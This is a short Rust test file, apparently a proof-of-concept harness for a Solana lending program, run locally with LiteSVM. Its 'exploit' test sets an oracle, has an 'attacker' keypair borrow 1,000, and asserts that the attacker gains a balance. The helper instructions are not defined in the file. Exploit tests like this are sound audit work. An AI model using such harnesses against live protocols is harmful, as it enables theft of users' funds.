use litesvm::LiteSVM;
use solana_sdk::account::Account;
use solana_sdk::instruction::Instruction;
use solana_sdk::pubkey::Pubkey;
use solana_sdk::signature::{Keypair, Signer};
use solana_sdk::transaction::Transaction;

fn send(svm: &mut LiteSVM, ix: Instruction, signers: &[&Keypair]) {
    let payer = signers[0].pubkey();
    let tx = Transaction::new_signed_with_payer(&[ix], Some(&payer), signers, svm.latest_blockhash());
    svm.send_transaction(tx).unwrap();
}

#[test]
fn exploit() {
    let mut svm = LiteSVM::new();
    let admin = Keypair::new();
    let attacker = Keypair::new();
    let vault = Pubkey::new_unique();
    let pool_pda = Pubkey::new_unique();
    send(&mut svm, set_oracle_ix(&Pubkey::new_unique()), &[&admin]);
    send(&mut svm, borrow_ix(&attacker.pubkey(), 1_000), &[&attacker]);
    assert!(svm.get_balance(&attacker.pubkey()).unwrap() > 0);
}
